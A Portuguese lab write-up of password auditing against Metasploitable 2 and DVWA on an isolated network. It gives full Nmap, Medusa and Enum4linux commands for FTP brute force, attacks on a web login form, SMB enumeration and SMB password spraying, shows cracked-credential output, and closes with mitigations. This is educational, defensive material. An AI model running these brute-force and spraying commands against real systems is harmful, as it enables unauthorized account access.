# 🛡️ Laboratório de Segurança: Auditoria de Senhas com Kali Linux e Medusa

Laboratório prático de auditoria de senhas utilizando Kali Linux, Medusa e máquinas vulneráveis em ambiente controlado.

---

## 1. Sobre o projeto

Este projeto apresenta a implementação de um laboratório controlado de **Segurança da Informação**, com o objetivo de estudar ataques de força bruta (*Brute Force*) e *Password Spraying*.

Configurei duas máquinas virtuais e utilizei a ferramenta **Medusa** para testar a segurança de autenticação em serviços vulneráveis. Durante a configuração inicial do **Metasploitable 2**, enfrentei um problema de virtualização que foi solucionado com apoio técnico:

* **Problema:** O sistema não saía da tela `starting up...` e ficava travado.
* **Solução:** Editar os parâmetros de boot do kernel e acrescentar as flags `noapic` e `nolapic`.
* **Contexto técnico:** O **APIC** (*Advanced Programmable Interrupt Controller*, ou Controlador Avançado de Interrupções Programável) é a arquitetura de hardware que gerencia e direciona interrupções entre os periféricos e os núcleos do processador nos computadores modernos.

---

## 2. Objetivos

* Compreender o funcionamento de ataques de força bruta.
* Identificar hosts e serviços de rede com **Nmap**.
* Utilizar o **Medusa** para auditoria de autenticação.
* Realizar enumeração de usuários e compartilhamentos com **Enum4linux**.
* Compreender técnicas de **Password Spraying**.
* Identificar riscos relacionados a credenciais fracas.
* Apresentar medidas práticas de prevenção e mitigação.

---

## 3. Ambiente utilizado

| Componente | Descrição |
| :--- | :--- |
| **Sistema operacional** | Kali Linux |
| **Virtualização** | Oracle VirtualBox |
| **Máquina vulnerável** | Metasploitable 2 |
| **Aplicação Web** | DVWA (*Damn Vulnerable Web Application*) |
| **Ferramentas** | Nmap, Medusa e Enum4linux |
| **IP do alvo** | `192.168.56.102` |
| **Rede** | Host-only |

---

## 4. Reconhecimento e identificação de serviços

Nesta etapa foram realizados testes de conectividade e reconhecimento de rede utilizando `ping` e **Nmap**.

### 4.1 Verificação de conectividade

Comando utilizado para verificar a comunicação entre o Kali Linux e a máquina de destino:

```bash
ping -c 3 192.168.56.102
```

### 4.2 Identificação de hosts e serviços

Comandos utilizados para realizar o reconhecimento de hosts ativos na rede:

```bash
nmap -v 10.0.2.15
nmap -v 10.0.2.15/24
```

Para identificar os serviços e versões em execução nas portas selecionadas do alvo:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

> <img width="634" height="306" alt="image" src="https://github.com/user-attachments/assets/708926e8-d0b4-4b57-807b-361f8aa8b524" />

---

## 5. Teste de autenticação FTP

Nesta etapa foi utilizado o serviço **FTP** (porta 21) da máquina Metasploitable 2 para estudar a resistência da autenticação a tentativas automatizadas.

### 5.1 Acesso ao serviço

```bash
ftp 192.168.56.102
```

### 5.2 Criação das wordlists

Lista de usuários:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

Lista de senhas:

```bash
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```

### 5.3 Auditoria com Medusa

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

**Explicação dos parâmetros:**
* `-h`: endereço IP do alvo.
* `-U`: arquivo contendo a lista de usuários.
* `-P`: arquivo contendo a lista de senhas.
* `-M ftp`: módulo de autenticação FTP.
* `-t 6`: quantidade de tentativas paralelas por host.

**Resultado observado:** Foram encontradas combinações válidas de usuários e senhas fracas, permitindo o acesso ao serviço FTP do alvo.

<img width="632" height="442" alt="image" src="https://github.com/user-attachments/assets/2dd29dc0-7152-4c50-b008-1f0e2c37b7b6" />


---

## 6. Teste de autenticação Web com DVWA

Nesta etapa foram realizados testes de configuração da ferramenta Medusa para interagir com o formulário de autenticação da aplicação web **DVWA**.

### 6.1 Configuração do teste

Arquivos utilizados:
* `users.txt`
* `pass.txt`

### 6.2 Comandos experimentais

Comandos testados durante o ajuste dos parâmetros HTTP:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'/username=^USER^&password=^PASS^&Login' -m 'FAIL=Login failed' -t 6
```

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'/username=^USER^&password=^PASS^&Login=login' -m 'FAIL=Login failed' -t 6
```

Consulta à documentação de ajuda do módulo HTTP:

```bash
medusa -M http -q
```

> **Observação:** Os comandos acima representam os testes registrados no histórico do laboratório. A compatibilidade dos parâmetros e a resposta do servidor variam conforme a configuração de sessão e tokens CSRF da aplicação.

---

## 7. Enumeração de usuários e informações SMB

Nesta etapa foi utilizada a ferramenta **Enum4linux** para coletar informações disponibilizadas pelo serviço SMB da máquina vulnerável.

### 7.1 Execução da enumeração

```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

**Explicação:**
* `enum4linux`: ferramenta de enumeração de sistemas Windows e Samba (SMB).
* `-a`: executa um conjunto completo de verificações de enumeração.
* `tee`: exibe a saída no terminal e salva simultaneamente em arquivo.
* `enum4_output.txt`: arquivo gerado para armazenar os resultados.

<img width="808" height="437" alt="image" src="https://github.com/user-attachments/assets/61cf784c-8856-4ef8-9873-931cb1fb798e" />
<img width="827" height="442" alt="image" src="https://github.com/user-attachments/assets/8a636e89-1547-40f8-88f0-616e1487859e" />
<img width="821" height="521" alt="image" src="https://github.com/user-attachments/assets/809bc46d-1ab3-440a-8e0b-b93ff9e98c85" />





Para consultar o arquivo salvo:

```bash
less enum4_output.txt
```

---

## 8. Password Spraying em SMB

Nesta etapa foram preparados arquivos específicos para testar senhas comuns contra múltiplos usuários no serviço SMB.

### 8.1 Criação da lista de usuários

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

### 8.2 Criação da lista de senhas

```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

### 8.3 Auditoria com Medusa

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Explicação dos parâmetros:**
* `-h`: endereço IP do alvo.
* `-U`: arquivo com a lista de usuários.
* `-P`: arquivo com a lista de senhas (ou `-p` para testar uma única senha).
* `-M smbnt`: módulo de autenticação SMB NT.
* `-t`: tentativas paralelas por host.
* `-T`: quantidade de hosts processados em paralelo.

**Resultado observado no terminal:**

```text
ACCOUNT FOUND: [smbnt]
Host: 192.168.56.102
User: msfadmin
SUCCESS (ADMIN\$ - Access Allowed)
```

<img width="632" height="434" alt="image" src="https://github.com/user-attachments/assets/838f5cc4-60ee-48ea-92b5-dcac447bd6f7" />
<img width="629" height="353" alt="image" src="https://github.com/user-attachments/assets/fc85ffa1-8f27-47ba-a797-5d3df9da0014" />


---

## 9. Principais aprendizados

* **Complexidade de senhas:** Evitar senhas fracas ou sequenciais (ex.: `123`, `123456`, `5678`). Utilizar senhas longas e complexas combinando letras maiúsculas, minúsculas, números e caracteres especiais (`@`, `%`, `&`, `#`), além de atualizá-las periodicamente.
* **Ambiente controlado:** Sempre realizar testes de intrusão e auditorias exclusivamente em ambientes isolados e seguros.
* **Ética e legalidade:** Nunca realizar varreduras ou testes de autenticação em sistemas sem autorização explícita do proprietário.

---

## 10. Recomendações de segurança

* Utilizar senhas fortes e exclusivas para cada serviço.
* Implementar autenticação multifator (**MFA**).
* Configurar políticas de bloqueio ou atraso após tentativas falhas consecutivas (*Account Lockout* / *Fail2Ban*).
* Monitorar logs de acesso continuamente para identificar anomalias e tentativas suspeitas.
* Desabilitar serviços e portas desnecessárias (como FTP sem criptografia ou SMB exposto).
* Manter sistemas operacionais e aplicações sempre atualizados.
* Restringir o acesso à rede por meio de regras de firewall e segmentação.

---

## 11. Evidências

As capturas de tela dos testes e resultados estão anexadas diretamente nas respectivas seções deste documento.

---

## 12. Considerações finais

Nenhum sistema está completamente invulnerável, mas a aplicação consistente de boas práticas e políticas de segurança em ambientes domésticos e corporativos dificulta significativamente a ação de agentes mal-intencionados. Muitas falhas exploradas na prática não exigem técnicas avançadas, mas sim o aproveitamento de configurações padrão e senhas fracas. Por isso, o conhecimento técnico deve estar sempre aliado à ética profissional e à defesa cibernética.

> ⚠️ **Aviso:** Laboratório desenvolvido exclusivamente em ambiente virtual controlado, para fins estritamente educacionais.
